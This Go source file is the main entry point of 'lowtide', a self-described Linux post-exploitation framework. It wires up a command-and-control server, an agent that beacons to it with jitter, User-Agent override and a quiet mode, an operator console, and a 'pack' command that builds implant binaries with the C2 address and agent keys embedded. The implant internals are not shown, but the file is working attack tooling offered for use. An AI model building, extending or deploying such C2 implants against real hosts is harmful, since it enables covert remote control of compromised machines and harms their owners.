// lowtide — a compact Linux post-exploitation framework.
//
// One binary carries every role: server, agent, operator console, key
// generator and implant builder.
package main

import (
	"crypto/rand"
	"encoding/hex"
	"flag"
	"fmt"
	"os"
	"os/exec"
	"runtime"
	"strings"
	"time"

	"github.com/mrofcodyx/lowtide/internal/agent"
	"github.com/mrofcodyx/lowtide/internal/op"
	"github.com/mrofcodyx/lowtide/internal/proto"
	"github.com/mrofcodyx/lowtide/internal/server"
)

// version can be overridden with -ldflags "-X main.version=...".
var version = "0.2.0"

// Embedded when the binary is produced by `lowtide pack`. A packed binary
// carries the agent id and its derived agent key — never the master key.
var (
	embedServer = ""
	embedID     = ""
	embedKey    = ""
)

func main() {
	os.Exit(run(os.Args[1:]))
}

func usage() {
	fmt.Fprintf(os.Stderr, `lowtide %s — compact Linux post-exploitation framework

usage: lowtide <command> [flags]

  genkey   create a 32-byte master key file
  server   start the C2 server (agent beacon endpoint + operator API)
  agent    run an agent on this host
  op       open the operator console
  pack     build an agent binary with server URL and a derived agent key embedded
  version  print version

run "lowtide <command> -h" for command flags.
`, version)
}

func run(args []string) int {
	if len(args) == 0 {
		// A packed binary runs as an agent with its embedded configuration.
		if embedServer != "" {
			return cmdAgent(nil)
		}
		usage()
		return 2
	}
	switch args[0] {
	case "genkey":
		return cmdGenkey(args[1:])
	case "server":
		return cmdServer(args[1:])
	case "agent":
		return cmdAgent(args[1:])
	case "op":
		return cmdOp(args[1:])
	case "pack":
		return cmdPack(args[1:])
	case "version", "-V", "--version":
		fmt.Printf("lowtide %s (%s/%s, %s)\n", version, runtime.GOOS, runtime.GOARCH, runtime.Version())
		return 0
	case "-h", "--help", "help":
		usage()
		return 0
	}
	fmt.Fprintf(os.Stderr, "lowtide: unknown command %q\n", args[0])
	usage()
	return 2
}

func cmdGenkey(args []string) int {
	fs := flag.NewFlagSet("genkey", flag.ExitOnError)
	out := fs.String("out", "lowtide.key", "key file to write (mode 0600)")
	fs.Parse(args)
	k, err := proto.NewKey()
	if err != nil {
		fmt.Fprintln(os.Stderr, "genkey:", err)
		return 1
	}
	content := "# lowtide master key — keep this file secret\n" + k.String() + "\n"
	if err := os.WriteFile(*out, []byte(content), 0o600); err != nil {
		fmt.Fprintln(os.Stderr, "genkey:", err)
		return 1
	}
	fmt.Printf("wrote %s\n", *out)
	return 0
}

func cmdServer(args []string) int {
	fs := flag.NewFlagSet("server", flag.ExitOnError)
	listen := fs.String("listen", "127.0.0.1:8433", "listen address")
	keyFile := fs.String("key", "lowtide.key", "master key file")
	token := fs.String("token", os.Getenv("LOWTIDE_TOKEN"), "operator bearer token (optional)")
	audit := fs.String("audit", "", "append JSONL events to this file")
	tlsCert := fs.String("tls-cert", "", "TLS certificate file")
	tlsKey := fs.String("tls-key", "", "TLS key file")
	fs.Parse(args)
	key, err := proto.LoadKeyFile(*keyFile)
	if err != nil {
		fmt.Fprintln(os.Stderr, "server:", err)
		return 1
	}
	cfg := server.Config{
		Listen: *listen, Key: key, OpToken: *token, AuditPath: *audit,
		TLSCert: *tlsCert, TLSKey: *tlsKey,
	}
	if err := server.New(cfg).Run(); err != nil {
		fmt.Fprintln(os.Stderr, "server:", err)
		return 1
	}
	return 0
}

func readKeyLine(path string) (proto.Key, error) {
	b, err := os.ReadFile(path)
	if err != nil {
		return proto.Key{}, err
	}
	for _, line := range strings.Split(string(b), "\n") {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		return proto.ParseKey(line)
	}
	return proto.Key{}, fmt.Errorf("empty key file %s", path)
}

func cmdAgent(args []string) int {
	fs := flag.NewFlagSet("agent", flag.ExitOnError)
	srv := fs.String("server", embedServer, "server base URL, e.g. http://10.0.0.5:8433")
	id := fs.String("id", embedID, "agent id (default: from --id, embedded, or hostname-rand4)")
	keyFile := fs.String("key", "", "master key file (derives this agent's key from the id)")
	keyHex := fs.String("key-hex", "", "master key as hex (derives this agent's key)")
	agentKeyHex := fs.String("agent-key", embedKey, "derived agent key as hex (set in packed binaries)")
	agentKeyFile := fs.String("agent-key-file", "", "file holding the derived agent key")
	wait := fs.Duration("wait", 20*time.Second, "long-poll hold time per beacon")
	jitter := fs.Float64("jitter", 0.25, "random pause fraction applied between cycles (0..1)")
	quiet := fs.Bool("quiet", false, "no log output")
	insecure := fs.Bool("insecure", false, "skip TLS verification")
	tlsFP := fs.String("tls-fingerprint", "", "pin the server TLS certificate by hex sha256 fingerprint")
	noProxy := fs.Bool("no-proxy", false, "ignore HTTP(S)_PROXY environment")
	ua := fs.String("ua", "", "User-Agent header override")
	fs.Parse(args)
	if *srv == "" {
		fmt.Fprintln(os.Stderr, "agent: --server is required (or build with `lowtide pack`)")
		return 2
	}
	if *id == "" {
		*id = agent.RandomID()
	}
	var ak proto.Key
	var err error
	switch {
	case *agentKeyFile != "":
		ak, err = readKeyLine(*agentKeyFile)
	case *agentKeyHex != "":
		ak, err = proto.ParseKey(*agentKeyHex)
	case *keyFile != "" || *keyHex != "":
		var master proto.Key
		if *keyFile != "" {
			master, err = proto.LoadKeyFile(*keyFile)
		} else {
			master, err = proto.ParseKey(*keyHex)
		}
		if err == nil {
			ak = master.AgentKey(*id)
		}
	default:
		err = fmt.Errorf("no key: pass --key (master, derives the per-agent key), --agent-key, or build with `lowtide pack`")
	}
	if err != nil {
		fmt.Fprintln(os.Stderr, "agent:", err)
		return 1
	}
	a, err := agent.New(agent.Config{
		Server: *srv, Key: ak, ID: *id, Wait: *wait, Jitter: *jitter,
		Quiet: *quiet, Insecure: *insecure, TLSFingerprint: *tlsFP,
		NoProxy: *noProxy, UserAgent: *ua,
	})
	if err != nil {
		fmt.Fprintln(os.Stderr, "agent:", err)
		return 1
	}
	if err := a.Run(); err != nil {
		fmt.Fprintln(os.Stderr, "agent:", err)
		return 1
	}
	return 0
}

func cmdOp(args []string) int {
	fs := flag.NewFlagSet("op", flag.ExitOnError)
	srv := fs.String("server", "http://127.0.0.1:8433", "server base URL")
	keyFile := fs.String("key", "lowtide.key", "master key file")
	token := fs.String("token", os.Getenv("LOWTIDE_TOKEN"), "operator bearer token")
	insecure := fs.Bool("insecure", false, "skip TLS verification")
	tlsFP := fs.String("tls-fingerprint", "", "pin the server TLS certificate by hex sha256 fingerprint")
	noProxy := fs.Bool("no-proxy", false, "ignore HTTP(S)_PROXY environment")
	fs.Parse(args)
	key, err := proto.LoadKeyFile(*keyFile)
	if err != nil {
		fmt.Fprintln(os.Stderr, "op:", err)
		return 1
	}
	client := op.New(op.Config{
		Server: *srv, Key: key, Token: *token, Insecure: *insecure,
		TLSFingerprint: *tlsFP, NoProxy: *noProxy,
	})
	return op.REPL(client)
}

func cmdPack(args []string) int {
	fs := flag.NewFlagSet("pack", flag.ExitOnError)
	out := fs.String("o", "agent.bin", "output binary")
	srv := fs.String("server", "", "server URL to embed")
	keyFile := fs.String("key", "lowtide.key", "master key file (not embedded; used to derive the agent key)")
	id := fs.String("id", "", "agent id for this implant (default: ag-<8 hex>)")
	fs.Parse(args)
	if *srv == "" {
		fmt.Fprintln(os.Stderr, "pack: --server is required")
		return 2
	}
	master, err := proto.LoadKeyFile(*keyFile)
	if err != nil {
		fmt.Fprintln(os.Stderr, "pack:", err)
		return 1
	}
	if *id == "" {
		b := make([]byte, 4)
		rand.Read(b)
		*id = "ag-" + hex.EncodeToString(b)
	}
	ak := master.AgentKey(*id)
	ld := fmt.Sprintf("-s -w -X main.embedServer=%s -X main.embedID=%s -X main.embedKey=%s", *srv, *id, ak.String())
	cmd := exec.Command("go", "build", "-buildvcs=false", "-trimpath", "-ldflags", ld, "-o", *out, ".")
	cmd.Stdout, cmd.Stderr = os.Stdout, os.Stderr
	if err := cmd.Run(); err != nil {
		fmt.Fprintln(os.Stderr, "pack:", err)
		return 1
	}
	fmt.Printf("wrote %s (server %s, agent id %s, derived key embedded; master key not embedded)\n", *out, *srv, *id)
	return 0
}
